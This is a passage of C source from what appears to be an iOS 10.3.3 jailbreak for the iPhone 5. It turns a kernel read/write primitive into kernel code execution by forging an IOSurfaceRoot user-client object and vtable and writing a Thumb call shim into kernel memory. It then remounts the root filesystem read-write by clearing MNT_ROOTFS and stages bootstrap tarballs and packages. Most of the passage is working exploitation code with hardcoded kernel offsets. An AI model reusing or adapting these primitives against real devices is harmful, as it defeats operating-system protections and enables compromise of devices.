    char l[220];
    uint32_t kslide = kslide_of(kb);
    mach_port_t svc = IOServiceGetMatchingService(kIOMasterPortDefault,
                                                  IOServiceMatching("IOSurfaceRoot"));
    if (!svc) { tf_mlog("kx: no IOSurfaceRoot"); return -1; }
    mach_port_t uc = 0;
    kern_return_t kr = IOServiceOpen(svc, mach_task_self(), 0, &uc);
    (void)IOObjectRelease(svc);
    if (kr != KERN_SUCCESS) {
        snprintf(l, sizeof l, "kx: IOServiceOpen kr=0x%x", kr); tf_mlog(l);
        return -2;
    }
    uint32_t portk = (uint32_t)find_port(uc, task_self_addr());
    uint32_t obj = 0, vt = 0;
    if (portk >= 0x80000000u) obj = (uint32_t)kread_uintptr(portk + KX_IP_KOBJECT);
    if (obj >= 0x80000000u) vt = (uint32_t)kread_uintptr(obj);
    snprintf(l, sizeof l, "kx: uc=0x%x port=0x%x obj=0x%x vt=0x%x", uc, portk, obj, vt);
    tf_mlog(l);
    if (vt < 0x80000000u) return -3;

    uint32_t slot = (uint32_t)kread_uintptr(vt + KX_SLOT_TRAP * 4);
    uint32_t probe = (slot >= 0x80000000u) ? (uint32_t)kread_uintptr(slot & ~1u) : 0;
    snprintf(l, sizeof l, "kx: slot=0x%x probe=0x%08x", slot, probe);
    tf_mlog(l);
    if (probe != 0x47702000u) {          /* movs r0,#0 ; bx lr */
        tf_mlog("kx: slot guard failed, not getExternalTrapForIndex");
        return -4;
    }

    void *buf = malloc(0x1000);
    uint32_t vtab = (uint32_t)kmem_alloc(0x1000);
    uint32_t fake = (uint32_t)kmem_alloc(0x1000);
    if (!buf || !vtab || !fake) { if (buf) free(buf); tf_mlog("kx: alloc failed"); return -5; }
    if (kread(vt, buf, 0x1000) != 0x1000) { free(buf); tf_mlog("kx: vtab read short"); return -6; }
    if (kwrite(vtab, buf, 0x1000) != 0x1000) { free(buf); tf_mlog("kx: vtab write short"); return -7; }
    memset(buf, 0, 0x1000);
    if (kread(obj, buf, 0x5c) != 0x5c) { free(buf); tf_mlog("kx: client read short"); return -8; }
    if (kwrite(fake, buf, 0x5c) != 0x5c) { free(buf); tf_mlog("kx: client write short"); return -9; }
    free(buf);

    kwrite_uintptr(vtab + KX_SLOT_TRAP * 4, (uintptr_t)(kslide + KX_GADGET_LDR));
    kwrite_uintptr(fake, vtab);                 /* vtable */
    kwrite_uint32(fake + 0x04, 100);            /* OSObject retain count */
    kwrite_uintptr(fake + 0x0c, fake + 0x100);  /* trap pointer */
    kwrite_uint32(fake + 0x5c, 100);            /* IOUserClient __ipc */
    kwrite_uintptr(portk + KX_IP_KOBJECT, fake);
    g_kx_uc = uc; g_kx_port_kaddr = portk; g_kx_real_obj = obj;
    g_kx_fake_obj = fake; g_kx_fake_vtab = vtab; g_kx_state = 1;
    tf_mlog("kx: ready");
    return 0;
}

static uint32_t kx_call(uint32_t fn, uint32_t x0, uint32_t x1, uint32_t x2,
                        uint32_t x3, uint32_t x4, uint32_t x5, uint32_t x6)
{
    if (g_kx_state != 1) return 0xffffffffu;
    kwrite_uint32(g_kx_fake_obj + 0x100, x0);
    kwrite_uint32(g_kx_fake_obj + 0x104, fn);
    kwrite_uint32(g_kx_fake_obj + 0x108, 0);
    return (uint32_t)IOConnectTrap6(g_kx_uc, 0, x1, x2, x3, x4, x5, x6);
}

static void kx_term(void)
{
    if (g_kx_state == 1 && g_kx_port_kaddr)
        kwrite_uintptr(g_kx_port_kaddr + KX_IP_KOBJECT, g_kx_real_obj);
    g_kx_state = 0;
    /* the fake vtable/client allocations are intentionally leaked: these are
       memory-object mappings and mach_vm_deallocate on them asserts in VM */
}

/* ---- general kernel calls with stack arguments --------------------------
   The IOSurface trap dispatches r0-r6 only, so any primitive whose ABI puts
   arguments on the stack (5+ args, or a 64-bit arg before the 4th) is out of
   reach - which is exactly the case for buf_meta_bread(vp, blkno64, size,
   ctx, bpp).  A 60-byte Thumb stub in kernel memory closes the gap: it takes
   a table pointer in r0 (the trap's object) and assembles a full AAPCS call
   from 9 words: r0-r3, 4 stack words, fn.  Same risk class as the existing
   kexec work (a prefetch abort would panic-reboot before any transaction),
   and it is self-tested against the trap-called vfs_context_current before
   it is trusted. */
static uint32_t g_shim, g_shim_table, g_shim_out;
static int g_shim_ok;

/* Static addresses, all verified in the 10.3.3 iPhone5 kernelcache:
   _buf_meta_bread (vp, blkno64, size, ctx, bpp*) - ctx/bpp on the stack,
   _buf_dataptr, _buf_bdwrite (delayed-write release of a clean buffer:
   content-identical, so the eventual flush is a no-op write). */
#define TF_BUF_META_BREAD 0x800ed65eu
#define TF_BUF_DATAPTR    0x800e9db2u
#define TF_BUF_BDWRITE    0x800ed8f8u
#define TF_VFS_CTX_CUR    0x8011307eu

static int shim_init(mach_port_t tp, uint32_t kb)
{
    static const uint16_t code[] = {
        0xB510,                 /* push {r4, lr}                       */
        0x1C04,                 /* movs r4, r0        ; table          */
        0x6820,                 /* ldr  r0, [r4, #0]                   */
        0x6861,                 /* ldr  r1, [r4, #4]                   */
        0x68A2,                 /* ldr  r2, [r4, #8]                   */
        0x68E3,                 /* ldr  r3, [r4, #12]                  */
        0xB084,                 /* sub  sp, sp, #16                    */
        0xF8D4, 0xC010,         /* ldr.w ip, [r4, #16]                 */
        0xF8CD, 0xC000,         /* str.w ip, [sp, #0]                  */
        0xF8D4, 0xC014,         /* ldr.w ip, [r4, #20]                 */
        0xF8CD, 0xC004,         /* str.w ip, [sp, #4]                  */
        0xF8D4, 0xC018,         /* ldr.w ip, [r4, #24]                 */
        0xF8CD, 0xC008,         /* str.w ip, [sp, #8]                  */
        0xF8D4, 0xC01C,         /* ldr.w ip, [r4, #28]                 */
        0xF8CD, 0xC00C,         /* str.w ip, [sp, #12]                 */
        0xF8D4, 0xC020,         /* ldr.w ip, [r4, #32] ; fn            */
        0x47E0,                 /* blx  ip                             */
        0xB004,                 /* add  sp, sp, #16                    */
        0xBD10,                 /* pop  {r4, pc}                       */
    };
    uint32_t page = (uint32_t)kmem_alloc(0x400);
    if (page < 0x80000000u) { tf_mlog("shim: alloc failed"); return -1; }
    if (kwrite(page, code, sizeof code) != sizeof code) {
        tf_mlog("shim: write failed");
        return -2;
    }
    g_shim = page;
    g_shim_table = page + 0x100;
    g_shim_out = page + 0x200;
    /* self-test: the shim must return the same context as the trap call.
       (Direct kx_call here - shim_call still gates on g_shim_ok.) */
    uint32_t via_trap = kx_call((kslide_of(kb) + 0x8011307eu) | 1u, 0, 0, 0, 0, 0, 0, 0);
    uint32_t table[9] = { 0, 0, 0, 0, 0, 0, 0, 0, (kb + TF_VFS_CTX_CUR) | 1u };
    if (kwrite(g_shim_table, table, sizeof table) != sizeof table) {
        tf_mlog("shim: table write failed");
        return -4;
    }
    uint32_t via_shim = kx_call((g_shim) | 1u, g_shim_table, 0, 0, 0, 0, 0, 0);
    char l[120];
    snprintf(l, sizeof l, "shim: page=0x%x self-test trap=0x%x shim=0x%x",
             page, via_trap, via_shim);
    tf_mlog(l);
    g_shim_ok = (via_trap == via_shim && via_trap != 0xffffffffu);
    return g_shim_ok ? 0 : -3;
}

static uint32_t shim_call(uint32_t fn, uint32_t a0, uint32_t a1, uint32_t a2,
                          uint32_t a3, uint32_t s0, uint32_t s1, uint32_t s2,
                          uint32_t s3)
{
    if (!g_shim_ok) return 0xffffffffu;
    kwrite_uint32(g_shim_table + 0x00, a0);
    kwrite_uint32(g_shim_table + 0x04, a1);
    kwrite_uint32(g_shim_table + 0x08, a2);
    kwrite_uint32(g_shim_table + 0x0c, a3);
    kwrite_uint32(g_shim_table + 0x10, s0);
    kwrite_uint32(g_shim_table + 0x14, s1);
    kwrite_uint32(g_shim_table + 0x18, s2);
    kwrite_uint32(g_shim_table + 0x1c, s3);
    kwrite_uint32(g_shim_table + 0x20, fn | 1u);
    return kx_call((g_shim) | 1u, g_shim_table, 0, 0, 0, 0, 0, 0);
}

/* Read one block through the vnode's own VNOP chain (blockmap + strategy
   read), log what comes back, then release it delayed-write.  This is the
   exact operation end_transaction performs on journal-area buffers before
   they are written - if it fails here, the journal failure is structural. */
static int tf_probe_block(mach_port_t tp, uint32_t ks, uint32_t vnode,
                           uint32_t blk, uint32_t size, const char *tag)
{
    char l[240];
    unsigned char hdr[16];
    uint32_t ctx = kx_call((ks + TF_VFS_CTX_CUR) | 1u, 0, 0, 0, 0, 0, 0, 0);
    if (ctx < 0x80000000u) {
        tf_mlog("probe: no context, skipped");
        return -1;
    }
    kvwrite32(tp, g_shim_out, 0);                       /* bpp slot */
    uint32_t r = shim_call(ks + TF_BUF_META_BREAD, vnode, blk, 0, size,
                           ctx, g_shim_out, 0, 0);
    uint32_t bp = 0;
    kvread32(tp, g_shim_out, &bp);
    snprintf(l, sizeof l, "probe %s: vp=0x%x blk=%u size=%u bread=%d bp=0x%x",
             tag, vnode, blk, size, (int)r, bp);
    tf_mlog(l);
    if (r != 0 || bp < 0x80000000u) return (int)r;
    uint32_t dp = shim_call(ks + TF_BUF_DATAPTR, bp, 0, 0, 0, 0, 0, 0, 0);
    if (dp >= 0x80000000u && kread(dp, hdr, sizeof hdr) == sizeof hdr) {
        uint32_t w0 = (uint32_t)hdr[0] | ((uint32_t)hdr[1] << 8) |
                      ((uint32_t)hdr[2] << 16) | ((uint32_t)hdr[3] << 24);
        uint32_t w1 = (uint32_t)hdr[8] | ((uint32_t)hdr[9] << 8) |
                      ((uint32_t)hdr[10] << 16) | ((uint32_t)hdr[11] << 24);
        uint32_t w2 = (uint32_t)hdr[12] | ((uint32_t)hdr[13] << 8) |
                      ((uint32_t)hdr[14] << 16) | ((uint32_t)hdr[15] << 24);
        snprintf(l, sizeof l,
                 "probe %s: dataptr=0x%x w0=0x%08x w2=0x%08x w3=0x%08x",
                 tag, dp, w0, w1, w2);
        tf_mlog(l);
    } else {
        tf_mlog("probe: dataptr unreadable");
    }
    uint32_t wr = shim_call(ks + TF_BUF_BDWRITE, bp, 0, 0, 0, 0, 0, 0, 0);
    snprintf(l, sizeof l, "probe %s: bdwrite=%d (release, unchanged content)",
             tag, (int)wr);
    tf_mlog(l);
    return (int)r;
}

/* Journal-file probe: find jnl->vnode (J+0x18 / J+0x28, whichever points at
   a vnode of this mount) and read the journal header block through it. */
static void tf_probe_journal(mach_port_t tp, uint32_t ks, uint32_t hfsmp,
                             uint32_t mp, const char *tag)
{
    char l[160];
    uint32_t J = 0;
    kvread32(tp, hfsmp + 0x3bc, &J);
    if (J < 0x80000000u) { tf_mlog("probe: no journal object"); return; }
    uint32_t jvnode = 0;
    static const uint32_t offs[] = { 0x18, 0x28 };
    for (unsigned i = 0; i < sizeof offs / sizeof offs[0] && !jvnode; i++) {
        uint32_t v = 0, vmnt = 0;
        kvread32(tp, J + offs[i], &v);
        if (v < 0x80000000u) continue;
        if (kvread32(tp, v + 0x84, &vmnt) == 0 && vmnt == mp) jvnode = v;
    }
    snprintf(l, sizeof l, "probe %s: jnl=0x%x jvnode=0x%x", tag, J, jvnode);
    tf_mlog(l);
    if (!jvnode) {
        tf_mlog("probe: journal vnode not identified");
        return;
    }
    /* journal header block: magic 0x4a4e4c78 at offset 0, start @8, end @0x10 */
    tf_probe_block(tp, ks, jvnode, 0, 1024, tag);
}


/* Journal state, straight from hfs-366.70.1 struct journal (armv7, 8-byte
   locks), reached via hfsmp->jnl (+0x3BC).  Proves whether the transaction
   was committed and whether home-location I/O completed; hfs_header_dirty==0
   proves none of this. */
static void journal_log(mach_port_t tp, uint32_t hfsmp, const char *tag)
{
    char l[240];
    uint32_t J = 0, H = 0;
    if (!hfsmp) { tf_mlog("jrn: no hfsmp"); return; }
    kvread32(tp, hfsmp + 0x3bc, &J);
    if (J < 0x80000000u) {
        snprintf(l, sizeof l, "jrn %s: jnl=0x%x", tag, J);
        tf_mlog(l);
        return;
    }
    uint32_t fl = 0, ab = 0, fls = 0, aio = 0, wh = 0, whf = 0;
    uint32_t cur = 0, comp = 0, act = 0, nst = 0, aS = 0, err = 0;
    kvread32(tp, J + 0x38, &fl);
    kvread32(tp, J + 0x40, &ab);
    kvread32(tp, J + 0x44, &fls);
    kvread32(tp, J + 0x48, &aio);
    kvread32(tp, J + 0x4c, &wh);
    kvread32(tp, J + 0x50, &whf);
    kvread32(tp, J + 0x68, &H);
    kvread32(tp, J + 0x84, &cur);
    kvread32(tp, J + 0x88, &comp);
    kvread32(tp, J + 0x8c, &act);
    kvread32(tp, J + 0x90, &nst);
    kvread32(tp, J + 0x9c, &aS);
    kvread32(tp, J + 0x12c, &err);
    snprintf(l, sizeof l,
             "jrn %s: J=0x%x fl=0x%x ab=%u fls=%u aio=%u wh=%u whf=%u err=%u nst=%u cur=0x%x act=0x%x",
             tag, J, fl, ab, fls, aio, wh, whf, err, nst, cur, act);
    tf_mlog(l);
    if (H >= 0x80000000u) {
        uint32_t magic = 0, seq = 0, hs = 0, he = 0, hsz = 0;
        kvread32(tp, H + 0x00, &magic);
        kvread32(tp, H + 0x08, &hs);
        kvread32(tp, H + 0x10, &he);
        kvread32(tp, H + 0x18, &hsz);
        kvread32(tp, H + 0x2c, &seq);
        snprintf(l, sizeof l,
                 "jrn %s: H=0x%x magic=0x%08x start=0x%x end=0x%x size=0x%x seq=0x%x activate=0x%x",
                 tag, H, magic, hs, he, hsz, seq, aS);
        tf_mlog(l);
    }
}

/* Deterministic write-open classification, per IOStorageFamily:
   devvp+0x4c -> specinfo, +0x0c -> rdev; MinorSlot via
   gIOMediaBSDClientGlobals gives bdevOpenLevel, whose 0x2 bit is writer. */
struct tf_dev_open {
    uint32_t devvp, rdev, major, minor, dopen, slot;
    uint32_t flags, bopen, blevel, media, media_writable, media_level;
};

static int dev_open_state(mach_port_t tp, uint32_t hfsmp, uint32_t ks,
                          struct tf_dev_open *s)
{
    uint32_t spec = 0, minors = 0, buckets = 0, bucket = 0;
    memset(s, 0, sizeof *s);
    if (kvread32(tp, hfsmp + 0x34, &s->devvp) != 0 || s->devvp < 0x80000000u)
        return -1;
    if (kvread32(tp, s->devvp + 0x4c, &spec) != 0 || spec < 0x80000000u)
        return -2;
    if (kvread32(tp, spec + 0x0c, &s->rdev) != 0) return -3;
    s->major = s->rdev >> 24;
    s->minor = s->rdev & 0xffffffu;
    if (kvread32(tp, ks + 0x803fc5acu + s->major * 0x1cu, &s->dopen) != 0)
        return -4;
    if (kvread32(tp, ks + 0x80587dc0u + 0x04, &minors) != 0 ||
        minors < 0x80000000u || kvread32(tp, minors, &buckets) != 0 ||
        buckets < 0x80000000u ||
        kvread32(tp, buckets + 4u * (s->minor >> 6), &bucket) != 0 ||
        bucket < 0x80000000u)
        return -5;
    s->slot = bucket + 0x38u * (s->minor & 0x3fu);
    kvread32(tp, s->slot + 0x00, &s->flags);
    kvread32(tp, s->slot + 0x20, &s->bopen);
    kvread32(tp, s->slot + 0x24, &s->blevel);
    kvread32(tp, s->slot + 0x0c, &s->media);
    if (s->media >= 0x80000000u) {
        uint32_t v = 0;
        kvread32(tp, s->media + 0x5c, &v);
        s->media_writable = (v >> 8) & 0xffu;
        kvread32(tp, s->media + 0x70, &s->media_level);
    }
    return 0;
}

static void dev_open_log(mach_port_t tp, uint32_t hfsmp, uint32_t ks,
                         const char *tag)
{
    char l[300];
    struct tf_dev_open s;
    int r = dev_open_state(tp, hfsmp, ks, &s);
    snprintf(l, sizeof l,
             "dev %s: state=%d devvp=0x%x rdev=0x%x maj=%u min=0x%x dopen=0x%x slot=0x%x flags=0x%x bopen=%u blevel=0x%x writer=%u media=0x%x mw=%u mlevel=0x%x",
             tag, r, s.devvp, s.rdev, s.major, s.minor, s.dopen, s.slot,
             s.flags, s.bopen, s.blevel, !!(s.blevel & 2u), s.media,
             s.media_writable, s.media_level);
    tf_mlog(l);
}

static void vh_disk_log(const char *tag)
{
    unsigned char vh[512];
    char l[240];
    memset(vh, 0, sizeof vh);
    errno = 0;
    int fd = open("/dev/disk0s1s1", O_RDONLY);
    if (fd < 0) {
        snprintf(l, sizeof l, "vh %s: open errno=%d", tag, errno);
        tf_mlog(l);
        return;
    }
    errno = 0;
    ssize_t r = pread(fd, vh, 512, 1024);
    int e = errno;
    unsigned char v0[16];
    memset(v0, 0, sizeof v0);
    errno = 0;
    ssize_t r0 = pread(fd, v0, 16, 0);
    int e0 = errno;
    close(fd);
    uint32_t atrb = ((uint32_t)vh[4] << 24) | ((uint32_t)vh[5] << 16) |
                    ((uint32_t)vh[6] << 8) | (uint32_t)vh[7];
    snprintf(l, sizeof l,
             "vh %s: r=%d e=%d b=%02x%02x%02x%02x%02x%02x%02x%02x sig=%02x%02x atrb=0x%08x",
             tag, (int)r, e, vh[0], vh[1], vh[2], vh[3], vh[4], vh[5], vh[6], vh[7],
             vh[0], vh[1], atrb);
    tf_mlog(l);
    snprintf(l, sizeof l, "vh %s@0: r=%d e=%d b=%02x%02x%02x%02x%02x%02x%02x%02x",
             tag, (int)r0, e0, v0[0], v0[1], v0[2], v0[3], v0[4], v0[5], v0[6], v0[7]);
    tf_mlog(l);
}

#define TF_MAX_DEBS 7
#define TF_JOURNAL_INVALID 0x00020000u
#define TF_JOURNAL_BAD_FLAGS 0x00070000u

struct tf_stage {
    char stage0[640];
    char procyon[640];
    char debs[TF_MAX_DEBS][640];
    int ndebs;
};

struct tf_journal_state {
    uint32_t J, flags, aborted, flushing, async_io, writing_header;
    uint32_t header_failed, header, cur_tr, active_tr, last_error;
    uint32_t magic, start, end, sequence;
};

static const char *tf_deb_names[TF_MAX_DEBS] = {
    "apt7-lib_0.7.25.3-14_iphoneos-arm.deb",
    "apt7-key_0.7.25.3-3_iphoneos-arm.deb",
    "berkeleydb_4.6.21-5_iphoneos-arm.deb",
    "apt7_0.7.25.3-9_iphoneos-arm.deb",
    "com.breakfast.app_1.1.0_iphoneos-arm.deb",
    "gnupg_1.4.8-4_iphoneos-arm.deb",
    "uikittools_1.1.12_iphoneos-arm.deb",
};

static int tf_deb_index(const char *name)
{
    for (int i = 0; i < TF_MAX_DEBS; i++)
        if (strcmp(name, tf_deb_names[i]) == 0) return i;
    return -1;
}

static const char *tf_stage_name(int i)
{
    if (i == 0) return STAGE0_NAME;
    if (i == 1) return PROCYON_NAME;
    return tf_deb_names[i - 2];
}

static char *tf_stage_path(struct tf_stage *st, int i)
{
    if (i == 0) return st->stage0;
    if (i == 1) return st->procyon;
    return st->debs[i - 2];
}

static int tf_stage_payload(const char *dir, struct tf_stage *st)
{
    uint32_t mask = 0;
    size_t off = 0;
    memset(st, 0, sizeof *st);

#if TESSERA_UNTETHER && !TESSERA_SITE
    /* Untether install needs only the installed-state tar; the bootstrap
       stage0 tar and the debs are not used by this path. */
    {
        const char *name = "__procyon.tar";
        char media[640], line[300];
        struct stat sb;
        snprintf(media, sizeof media, "/var/mobile/Media/%s", name);
        errno = 0;
        if (lstat(media, &sb) != 0) {
            snprintf(line, sizeof line, "stage untether: %s missing errno=%d", name, errno);
            tf_mlog(line);
            return -5;
        }
        const char *sha = sha_for(name, strlen(name));
        off_t bytes = 0;
        int ok = sha256_file_ok(media, sha, &bytes);
        if (!ok) {
            snprintf(line, sizeof line, "stage untether: %s %s", name,
                     ok < 0 ? "read-failed" : "sha256-mismatch");
            tf_mlog(line);
            return ok < 0 ? ok : -4;
        }
        snprintf(st->procyon, sizeof st->procyon, "%s", media);
        snprintf(line, sizeof line, "stage untether: %s bytes=%lld sha256=ok",
                 name, (long long)bytes);
        tf_mlog(line);
        st->ndebs = 0;
        return 0;
    }
#endif

    /* AFC exposes /var/mobile/Media.  Prefer each complete, verified file
       there and leave its path in tf_stage so extraction and dpkg consume it
       directly.  An existing but corrupt/unreadable file is a hard failure;
       the blob is only a fallback when that particular file is absent. */
    for (int i = 0; i < TF_MAX_DEBS + 2; i++) {
        const char *name = tf_stage_name(i);
        const char *sha = sha_for(name, strlen(name));
        char media[640], line[300];
        struct stat sb;
        snprintf(media, sizeof media, "/var/mobile/Media/%s", name);
        errno = 0;
        if (lstat(media, &sb) == 0) {
            off_t bytes = 0;
            int ok = sha256_file_ok(media, sha, &bytes);
            if (ok < 0) {
                snprintf(line, sizeof line,
                         "stage source=media name=%s read-failed code=%d", name, ok);
                tf_mlog(line);
                return ok;
            }
            if (!ok) {
                snprintf(line, sizeof line,
                         "stage source=media name=%s sha256=mismatch", name);
                tf_mlog(line);
                errno = EIO;
                return -4;
            }
            snprintf(tf_stage_path(st, i), 640, "%s", media);
            mask |= 1u << i;
            snprintf(line, sizeof line,
                     "stage source=media name=%s bytes=%lld sha256=ok",
                     name, (long long)bytes);
            tf_mlog(line);
        } else if (errno != ENOENT) {
            int e = errno;
            snprintf(line, sizeof line,
                     "stage source=media name=%s stat-failed errno=%d", name, e);
            tf_mlog(line);
            errno = e;
            return -errno;
        } else {
            snprintf(line, sizeof line, "stage media-missing name=%s; trying blob", name);
            tf_mlog(line);
        }
    }

    uint32_t complete = (1u << (TF_MAX_DEBS + 2)) - 1u;
    if (mask == complete) {
        st->ndebs = TF_MAX_DEBS;
        return 0;
    }

    /* A tiny blob containing only an unrelated pad.bin is valid here.  It is
       ignored, and matters only if one of the required Media files is absent. */
    if (!g_data || g_len < 8) { errno = ENOENT; return -5; }
    while (off + 4 <= g_len) {
        uint32_t nl = le32(g_data + off); off += 4;
        if (!nl || nl > 200 || off + nl + 4 > g_len) { errno = EINVAL; return -2; }
        char name[201];
        memcpy(name, g_data + off, nl); name[nl] = 0; off += nl;
        uint32_t dl = le32(g_data + off); off += 4;
        if (off + dl > g_len) { errno = EINVAL; return -3; }
        const unsigned char *body = g_data + off; off += dl;

        char *dst = NULL;
        uint32_t bit = 0;
        if (strcmp(name, STAGE0_NAME) == 0) { dst = st->stage0; bit = 1u; }
        else if (strcmp(name, PROCYON_NAME) == 0) { dst = st->procyon; bit = 2u; }
        else {
            int di = tf_deb_index(name);
            if (di >= 0) { dst = st->debs[di]; bit = 1u << (di + 2); }
        }
        if (!dst || (mask & bit)) continue; /* unknown/pad or Media already won */
        const char *sha = sha_for(name, nl);
        if (!sha || !sha256_ok(body, dl, sha)) {
            char line[300];
            snprintf(line, sizeof line,
                     "stage source=blob name=%s sha256=mismatch", name);
            tf_mlog(line);
            errno = EIO;
            return -4;
        }
        snprintf(dst, 640, "%s/%s", dir, name);
        int wr = write_all(dst, body, dl);
        if (wr != 0) return wr;
        mask |= bit;
        char line[300];
        snprintf(line, sizeof line,
                 "stage source=blob name=%s bytes=%u sha256=ok", name, dl);
        tf_mlog(line);
    }
    if (mask != complete) {
        for (int i = 0; i < TF_MAX_DEBS + 2; i++) {
            if (!(mask & (1u << i))) {
                char line[300];
                snprintf(line, sizeof line, "stage required-missing name=%s", tf_stage_name(i));
                tf_mlog(line);
            }
        }
        errno = ENOENT;
        return -5;
    }
    st->ndebs = TF_MAX_DEBS;
    return 0;
}

static int tf_mount_upgrade(mach_port_t tp, uint32_t kb, uint32_t mp,
                            uint32_t *hfsmp_out)
{
    char l[220];
    uint32_t mf0 = 0, mk0 = 0, mf1 = 0, mk1 = 0, hfsmp = 0, hf = 0;
    if (!mp || kvread32(tp, mp + 0x38, &mf0) != 0 ||
        kvread32(tp, mp + 0x3c, &mk0) != 0) return -1;

    /* Report 118: never write the mount_patch byte in kernel __TEXT.
       mach_vm_write to 0x801030e2+1 goes through vm_map_copyout into a
       read-only text page and panics (the panic names exactly that address).
       Clearing MNT_ROOTFS (0x4000) in the root mount is an ordinary __DATA
       write and produces the identical control flow at 0x801030e2: the
       branch target 0x80103166 never re-tests MNT_ROOTFS. */
    int had_rootfs = (mf0 & 0x4000u) != 0;
    if (had_rootfs && kvwrite32(tp, mp + 0x38, mf0 & ~0x4000u) != 0)
        return -2;

    if (mf0 & MNT_RDONLY) {
        /* Keep MNT_RDONLY and the mount-data state intact for mount_common;
           only drop the independent typename-update prohibition. */
        if (kvwrite32(tp, mp + 0x3c, mk0 & ~(0x800u | 0x04000000u)) != 0)
            return -3;
        static char dev[] = "/dev/disk0s1s1";
        static char args[0x1000];
        memset(args, 0, sizeof args);
        *(char **)args = dev;
        errno = 0;
        int mr = mount("hfs", "/", MNT_UPDATE, args);
        int me = errno;
        if (mk0 & 0x800u) {
            uint32_t now = 0;
            if (kvread32(tp, mp + 0x3c, &now) == 0)
                kvwrite32(tp, mp + 0x3c, now | 0x800u);
        }
        snprintf(l, sizeof l, "mount: rc=%d errno=%d mf0=0x%08x mk0=0x%08x",
                 mr, me, mf0, mk0);
        tf_mlog(l);
        if (mr != 0) {
            if (had_rootfs) {
                uint32_t now = 0;
                if (kvread32(tp, mp + 0x38, &now) == 0)
                    kvwrite32(tp, mp + 0x38, now | 0x4000u);
            }
            return -me;
        }
    }

    /* Restore only the ROOTFS bit, preserving whatever MNT_RDONLY state the
       update left. */
    if (had_rootfs) {
        uint32_t now = 0;
        if (kvread32(tp, mp + 0x38, &now) == 0)
            kvwrite32(tp, mp + 0x38, now | 0x4000u);
    }

    kvread32(tp, mp + 0x38, &mf1);
    kvread32(tp, mp + 0x3c, &mk1);
    kvread32(tp, mp + 0x8b4, &hfsmp);
    if (hfsmp >= 0x80000000u) kvread32(tp, hfsmp, &hf);
    snprintf(l, sizeof l, "mount: post mf=0x%08x mk=0x%08x hfsmp=0x%x hf=0x%08x",
             mf1, mk1, hfsmp, hf);
    tf_mlog(l);
    if ((mf1 & MNT_RDONLY) || hfsmp < 0x80000000u || (hf & 1u)) return -6;
    *hfsmp_out = hfsmp;
    return 0;
}

static int tf_ensure_writer(mach_port_t tp, uint32_t hfsmp, uint32_t ks)
{
    char l[220];
    struct tf_dev_open s;
    /* The device-open probe is advisory: its offsets are unexercised, and a
       wrong read must never abort the run - the canary below is the real
       gate.  Only the returned state decides whether the fallback open is
       attempted, and even its failure is left to the canary to judge. */
    int sr = dev_open_state(tp, hfsmp, ks, &s);
    dev_open_log(tp, hfsmp, ks, "after-mount");
    if (sr != 0) {
        tf_mlog("writer: probe failed (advisory; continuing)");
        return 0;
    }
    if (s.bopen && (s.blevel & 2u)) return 0;
    if (s.devvp < 0x80000000u || s.dopen < 0x80000000u) {
        tf_mlog("writer: devvp/dopen unreadable (advisory; continuing)");
        return 0;
    }

    uint32_t get = kx_call((ks + 0x800fe440u) | 1u, s.devvp, 0, 0, 0, 0, 0, 0);
    uint32_t dev = 0, proc = 0, op = 0xffffffffu, put = 0xffffffffu;
    if (get == 0) {
        dev = kx_call((ks + 0x80113fc4u) | 1u, s.devvp, 0, 0, 0, 0, 0, 0);
        proc = kx_call((ks + 0x802f3762u) | 1u, 0, 0, 0, 0, 0, 0, 0);
        op = kx_call(s.dopen, dev, FREAD | FWRITE, S_IFBLK, proc, 0, 0, 0);
        put = kx_call((ks + 0x800fbdfeu) | 1u, s.devvp, 0, 0, 0, 0, 0, 0);
    }
    snprintf(l, sizeof l, "writer: fallback get=%u dev=0x%x proc=0x%x open=%u put=%u",
             get, dev, proc, op, put);
    tf_mlog(l);
    if (get != 0 || op != 0) return 0;   /* advisory: the canary decides */
    sr = dev_open_state(tp, hfsmp, ks, &s);
    dev_open_log(tp, hfsmp, ks, "after-fallback");
    if (!(sr == 0 && s.bopen && (s.blevel & 2u)))
        tf_mlog("writer: still not writer after fallback (advisory)");
    return 0;
}

static int tf_read_journal(mach_port_t tp, uint32_t hfsmp,
                           struct tf_journal_state *s)
{
    memset(s, 0, sizeof *s);
    if (kvread32(tp, hfsmp + 0x3bc, &s->J) != 0 || s->J < 0x80000000u) {
        /* Journal detached for this boot (report 156): the read stays a
           diagnostic and reports J=0 instead of failing the commit. */
        return 0;
    }
    kvread32(tp, s->J + 0x38, &s->flags);
    kvread32(tp, s->J + 0x40, &s->aborted);
    kvread32(tp, s->J + 0x44, &s->flushing);
    kvread32(tp, s->J + 0x48, &s->async_io);
    kvread32(tp, s->J + 0x4c, &s->writing_header);
    kvread32(tp, s->J + 0x50, &s->header_failed);
    kvread32(tp, s->J + 0x68, &s->header);
    kvread32(tp, s->J + 0x84, &s->cur_tr);
    kvread32(tp, s->J + 0x8c, &s->active_tr);
    kvread32(tp, s->J + 0x12c, &s->last_error);
    if (s->header >= 0x80000000u) {
        kvread32(tp, s->header + 0x00, &s->magic);
        kvread32(tp, s->header + 0x08, &s->start);
        kvread32(tp, s->header + 0x10, &s->end);
        kvread32(tp, s->header + 0x2c, &s->sequence);
    }
    return 0;
}

static int tf_journal_healthy(const struct tf_journal_state *s)
{
    return s->J >= 0x80000000u && s->magic == 0x4a4e4c78u &&
           !(s->flags & TF_JOURNAL_BAD_FLAGS) && !s->aborted &&
           !s->flushing && !s->async_io && !s->writing_header &&
           !s->header_failed && !s->last_error;
}

static void tf_journal_state_log(const char *phase, const char *when,
                                 const struct tf_journal_state *s)
{
    char l[300];
    snprintf(l, sizeof l,
             "journal %s %s: J=0x%x flags=0x%x abort=%u flushing=%u async=%u writing=%u whf=%u err=%u magic=0x%08x cur=0x%x active=0x%x start=0x%x end=0x%x seq=0x%x healthy=%d",
             phase, when, s->J, s->flags, s->aborted, s->flushing,
             s->async_io, s->writing_header, s->header_failed, s->last_error,
             s->magic, s->cur_tr, s->active_tr, s->start, s->end,
             s->sequence, tf_journal_healthy(s));
    tf_mlog(l);
}

static int tf_commit(mach_port_t tp, uint32_t hfsmp, uint32_t ks,
                     const char *phase, int flush_header)
{
#if TESSERA_SEMI && !TESSERA_JPROBE
    /* Nothing is persisted in a semi-untether session: the live buffer cache
       and the AMFI patches are the jailbreak.  Skip all journal work. */
    (void)tp; (void)hfsmp; (void)ks; (void)phase; (void)flush_header;
    return 0;
#endif
    char l[300];
    struct tf_journal_state a, b;
    /* Journal reads stay as diagnostics; with the journal detached they
       report J=0 and never fail the commit (report 156). */
    tf_read_journal(tp, hfsmp, &a);
    tf_journal_state_log(phase, "pre", &a);
    if (a.J < 0x80000000u) {
